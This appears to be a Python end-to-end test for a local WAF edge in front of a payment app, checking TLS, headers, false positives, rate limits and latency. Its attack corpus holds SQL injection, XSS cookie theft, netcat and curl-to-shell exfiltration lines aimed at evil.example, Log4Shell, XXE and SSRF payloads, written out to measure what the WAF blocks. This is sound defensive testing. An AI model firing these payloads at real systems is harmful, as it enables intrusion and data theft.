"""The edge end to end (part 6), against your local Docker Compose stack with docker-compose.edge.yml:

    python edge/test_edge.py --mode transport        HTTPS only, redirect, TLS versions, headers, spoofed IPs
    python edge/test_edge.py --mode normal           every normal FortPay action through the WAF: nothing blocked?
    python edge/test_edge.py --mode attacks          a corpus of attack requests: how many does the WAF stop?
    python edge/test_edge.py --mode shared-limit --label redis-2-instances
    python edge/test_edge.py --mode latency --direct http://localhost:18080   (needs the app port published)

Writes edge/results/<mode>[-<label>].json. LOCAL ONLY: refuses any host but localhost. Needs the venv of siem/
(requests, pyotp) and REQUESTS_CA_BUNDLE=edge/certs/server.crt so requests trusts the self-signed certificate.
Reuses siem/simulate.py's helpers (register, login codes from Mailpit) with its API address pointed at the edge.
"""
import argparse
import json
import socket
import ssl
import statistics
import subprocess
import sys
import time
import uuid
from pathlib import Path
from urllib.parse import urlparse

import requests

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "siem"))
import simulate as sim  # noqa: E402  (needs the path line above)

EDGE = "https://localhost:8443"
PLAIN = "http://localhost:8080"
RESULTS = Path(__file__).resolve().parent / "results"
CERT = Path(__file__).resolve().parent / "certs" / "server.crt"
AUTH_LIMIT = 20                       # fortpay.limits.auth-requests-per-minute
LATENCY_REQUESTS = 200


def waf_blocked(answer: requests.Response) -> bool:
    """The WAF answers 403 with an HTML page; FortPay's own 403s are JSON. That's how the two are told apart."""
    return answer.status_code == 403 and "text/html" in answer.headers.get("Content-Type", "")


# ---------------------------------------------------------------- transport: what HTTPS and the headers look like
def tls_handshake(version: ssl.TLSVersion) -> bool:
    context = ssl.create_default_context(cafile=str(CERT))
    context.minimum_version = context.maximum_version = version
    try:
        with socket.create_connection(("localhost", 8443), timeout=5) as raw, \
                context.wrap_socket(raw, server_hostname="localhost"):
            return True
    except (ssl.SSLError, OSError):
        return False


def legacy_tls(version_flag: str) -> str:
    """Offers ONLY an old TLS version. Python's own OpenSSL refuses to even try TLS 1.0/1.1, which would prove nothing,
    so `openssl s_client` in a container, told to allow old protocols (SECLEVEL=0), tries it against the edge.
    Returns the server's answer as OpenSSL reports it: "alert protocol version" means the EDGE said no."""
    probe = subprocess.run(["docker", "run", "--rm", "--network", "host", "alpine/openssl", "s_client", "-connect",
                            "localhost:8443", version_flag, "-cipher", "DEFAULT@SECLEVEL=0"],
                           input="", capture_output=True, text=True, timeout=120)
    output = probe.stdout + probe.stderr
    if "alert protocol version" in output:
        return "refused by the edge (alert protocol version)"
    return "connected" if probe.returncode == 0 else "failed: " + output.strip().splitlines()[-1][:120]


def latest_audit_ip(email: str) -> str:
    query = ("SELECT a.ip FROM audit_events a JOIN users u ON u.id = a.user_id "
             f"WHERE u.email = '{email}' ORDER BY a.id DESC LIMIT 1")   # email is ours, made below: no user input
    out = subprocess.run(["docker", "compose", "exec", "-T", "db", "psql", "-U", "fortpay", "-d", "fortpay", "-tAc",
                          query], capture_output=True, text=True, check=True)
    return out.stdout.strip()


def transport() -> dict:
    plain = requests.get(PLAIN + "/actuator/health", allow_redirects=False, timeout=sim.TIMEOUT)
    secure = requests.get(EDGE + "/actuator/health", timeout=sim.TIMEOUT)
    email = sim.new_email("edge-ip")
    spoofer = sim.Client("198.51.100.10")             # claims to be in Frankfurt
    sim.register(spoofer, email)
    return {
        "http_status": plain.status_code,
        "http_redirects_to": plain.headers.get("Location"),
        "https_status": secure.status_code,
        "tls_1_2": tls_handshake(ssl.TLSVersion.TLSv1_2),
        "tls_1_3": tls_handshake(ssl.TLSVersion.TLSv1_3),
        "tls_1_1": legacy_tls("-tls1_1"),
        "tls_1_0": legacy_tls("-tls1"),
        "hsts": secure.headers.get("Strict-Transport-Security"),
        "server_header": secure.headers.get("Server"),
        "cors_header": secure.headers.get("Access-Control-Allow-Origin") or secure.headers.get(
            "Access-Control-Allow-Headers"),
        "spoofed_x_forwarded_for": spoofer.ip,
        "ip_in_audit_log": latest_audit_ip(email),
    }


# ---------------------------------------------------------------- normal: false positives on real use
def normal() -> dict:
    steps = []

    def step(name, answer, expected):
        steps.append({"step": name, "status": answer.status_code, "expected": expected, "waf_blocked": waf_blocked(answer)})
        return answer

    asha, ravi = sim.Client("203.0.113.10"), sim.Client("203.0.113.11")
    asha_email, ravi_email = sim.new_email("asha"), sim.new_email("ravi")
    step("register", asha.post("/api/auth/register", {"email": asha_email, "displayName": "Asha Rao"}), 202)
    asha_token = sim.verify(asha, asha_email)["accessToken"]
    ravi_token = sim.register(ravi, ravi_email)["accessToken"]
    step("profile", asha.get("/api/me", asha_token), 200)
    intent = step("top-up", asha.post("/api/topups", {"amountPaise": 500_000}, asha_token, str(uuid.uuid4())), 201).json()
    step("gateway capture (dev)", asha.post(f"/api/dev/gateway/capture/{intent['id']}", None, asha_token), 200)
    step("wallet", asha.get("/api/wallet", asha_token), 200)
    note = "Dinner at Bikanervala's, split 50/50 (incl. tip & GST) -- thanks!"   # quotes, &, -- : a CRS classic
    key = str(uuid.uuid4())
    sent = step("transfer with a busy note", asha.post("/api/transfers", {"toEmail": ravi_email, "amountPaise": 12_000,
                                                                          "note": note}, asha_token, key), 201).json()
    step("same transfer replayed (idempotent)", asha.post("/api/transfers", {"toEmail": ravi_email, "amountPaise": 12_000,
                                                                             "note": note}, asha_token, key), 201)
    step("refund", ravi.post(f"/api/transfers/{sent['transferId']}/refunds", {"amountPaise": 2_000,
                                                                              "note": "you paid too much"},
                             ravi_token, str(uuid.uuid4())), 201)
    step("authenticator setup", asha.post("/api/me/totp/setup", None, asha_token), 200)
    landlord_email = sim.new_email("landlord")
    sim.register(sim.Client("203.0.113.12"), landlord_email)
    held = step("Rs 3,000 first payment, held by the fraud check (the APP's own 403, not the WAF's)",
                asha.post("/api/transfers", {"toEmail": landlord_email, "amountPaise": 300_000, "note": "rent"},
                          asha_token, str(uuid.uuid4())), 403)
    steps[-1]["error"] = held.json().get("error") if not waf_blocked(held) else None
    step("logout", asha.post("/api/auth/logout", {"refreshToken": "not-a-real-token"}), 204)
    wrong = [s for s in steps if s["status"] != s["expected"]]
    return {"steps": steps, "waf_blocked": sum(s["waf_blocked"] for s in steps), "unexpected": wrong}


# ---------------------------------------------------------------- attacks: what the WAF stops
ATTACKS = [
    ("sqli-login-email", "POST", "/api/auth/otp/request", {"email": "' OR '1'='1' --@x.com"}),
    ("sqli-union-query", "GET", "/api/wallet?page=1 UNION SELECT password FROM users", None),
    ("sqli-sleep-note", "POST", "/api/transfers", {"toEmail": "a@b.co", "amountPaise": 100,
                                                    "note": "1'; SELECT pg_sleep(10);--"}),
    ("sqli-stacked-path", "GET", "/api/topups/1;DROP TABLE users", None),
    ("xss-script-note", "POST", "/api/transfers", {"toEmail": "a@b.co", "amountPaise": 100,
                                                    "note": "<script>fetch('//evil.example/'+document.cookie)</script>"}),
    ("xss-img-onerror", "POST", "/api/auth/register", {"email": "x@y.co", "displayName": "<img src=x onerror=alert(1)>"}),
    ("xss-js-uri", "GET", "/api/me?next=javascript:alert(document.domain)", None),
    ("path-traversal", "GET", "/api/files?name=../../../../etc/passwd", None),
    ("path-traversal-encoded", "GET", "/api/files?name=%2e%2e%2f%2e%2e%2fetc%2fshadow", None),
    ("lfi-proc", "GET", "/api/me?f=/proc/self/environ", None),
    ("rce-shell-note", "POST", "/api/transfers", {"toEmail": "a@b.co", "amountPaise": 100,
                                                   "note": "; cat /etc/passwd | nc evil.example 4444"}),
    ("rce-subshell", "GET", "/api/me?x=$(curl%20evil.example/x.sh|sh)", None),
    ("log4shell-header", "GET", "/api/me", None, {"User-Agent": "${jndi:ldap://evil.example/a}"}),
    ("log4shell-body", "POST", "/api/auth/otp/request", {"email": "${jndi:ldap://evil.example/a}"}),
    ("spring4shell-class", "POST", "/api/auth/otp/request?class.module.classLoader.URLs%5B0%5D=0", {"email": "a@b.co"}),
    ("ssrf-metadata", "POST", "/api/topups", {"amountPaise": 100, "callback": "http://169.254.169.254/latest/meta-data/"}),
    ("php-injection", "GET", "/api/me?q=<?php system($_GET['c']); ?>", None),
    ("scanner-nikto", "GET", "/api/me", None, {"User-Agent": "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None)"}),
    ("scanner-sqlmap", "GET", "/api/me", None, {"User-Agent": "sqlmap/1.8#stable (https://sqlmap.org)"}),
    ("method-trace", "TRACE", "/api/me", None),
    ("method-delete", "DELETE", "/api/wallet", None),
    ("request-smuggling-te", "POST", "/api/auth/otp/request", {"email": "a@b.co"},
     {"Transfer-Encoding": "chunked, identity"}),
    ("header-crlf", "GET", "/api/me?lang=en%0d%0aSet-Cookie:%20admin=1", None),
    ("nosql-operator", "POST", "/api/auth/otp/verify", {"email": {"$ne": None}, "code": {"$gt": ""}}),
    ("java-deserialization", "POST", "/api/webhooks/gateway", "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA==",
     {"Content-Type": "application/x-java-serialized-object"}),
    ("xxe", "POST", "/api/webhooks/gateway",
     '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>',
     {"Content-Type": "application/xml"}),
    ("sqli-json-amount", "POST", "/api/transfers", {"toEmail": "a@b.co", "amountPaise": "100 OR 1=1"}),
    ("idor-sqli-uuid", "GET", "/api/topups/00000000-0000-0000-0000-000000000000' OR '1'='1", None),
    ("encoded-twice-traversal", "GET", "/api/%252e%252e/%252e%252e/etc/passwd", None),
    ("git-exposure", "GET", "/.git/config", None),
]


def attacks() -> dict:
    session = requests.Session()
    rows = []
    for case in ATTACKS:
        name, method, path, body = case[:4]
        headers = case[4] if len(case) > 4 else {}
        kwargs = {"json": body} if isinstance(body, dict) else {"data": body} if body else {}
        answer = session.request(method, EDGE + path, headers=headers, timeout=sim.TIMEOUT, **kwargs)
        rows.append({"attack": name, "status": answer.status_code, "waf_blocked": waf_blocked(answer)})
    blocked = sum(r["waf_blocked"] for r in rows)
    return {"attacks": len(rows), "blocked_by_waf": blocked,
            "reached_the_app": [r for r in rows if not r["waf_blocked"]], "rows": rows}


# ---------------------------------------------------------------- shared-limit: ISSUE-010 with several app instances
def shared_limit(label: str) -> dict:
    """40 'send me a code' requests from one IP within a few seconds. The limit is 20 a minute per IP: with buckets in
    Redis that holds however many instances there are; with buckets in memory every instance allows 20."""
    session = requests.Session()
    statuses = []
    for _ in range(2 * AUTH_LIMIT):
        answer = session.post(EDGE + "/api/auth/otp/request", json={"email": sim.new_email("limit")},
                              timeout=sim.TIMEOUT)
        statuses.append(answer.status_code)
    instances = subprocess.run(["docker", "compose", "ps", "-q", "app"], capture_output=True, text=True, check=True)
    return {"label": label, "app_instances": len(instances.stdout.split()), "requests": len(statuses),
            "accepted": statuses.count(202), "rate_limited": statuses.count(429), "limit_per_minute": AUTH_LIMIT}


# ---------------------------------------------------------------- latency: what the edge costs
def timed(session: requests.Session, url: str, token: str) -> list[float]:
    timings = []
    for _ in range(LATENCY_REQUESTS):
        started = time.perf_counter()
        answer = session.get(url + "/api/wallet", headers={"Authorization": f"Bearer {token}"}, timeout=sim.TIMEOUT)
        timings.append((time.perf_counter() - started) * 1000)
        assert answer.status_code == 200, answer.text
    return sorted(timings)


def latency(direct: str) -> dict:
    client, email = sim.Client("203.0.113.20"), sim.new_email("latency")
    token = sim.register(client, email)["accessToken"]
    summary = {}
    for label, url in (("direct", direct), ("edge", EDGE)):
        session = requests.Session()            # keep-alive, like a real app's HTTP client
        timings = timed(session, url, token)
        summary[label] = {"p50_ms": round(statistics.median(timings), 1),
                          "p95_ms": round(timings[int(len(timings) * 0.95) - 1], 1)}
    summary["requests_each"] = LATENCY_REQUESTS
    return summary


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--mode", choices=("transport", "normal", "attacks", "shared-limit", "latency"), required=True)
    parser.add_argument("--label", default="")
    parser.add_argument("--direct", default="http://localhost:18080", help="the app without the edge (latency mode)")
    args = parser.parse_args()
    if urlparse(args.direct).hostname != "localhost":
        sys.exit("test_edge.py only runs against localhost")
    sim.API = EDGE                               # every simulate.py helper now goes through the edge
    modes = {"transport": transport, "normal": normal, "attacks": attacks,
             "shared-limit": lambda: shared_limit(args.label), "latency": lambda: latency(args.direct)}
    result = modes[args.mode]()
    RESULTS.mkdir(exist_ok=True)
    name = args.mode + (f"-{args.label}" if args.label else "")
    (RESULTS / f"{name}.json").write_text(json.dumps(result, indent=2) + "\n")
    print(json.dumps(result, indent=2))


if __name__ == "__main__":
    main()
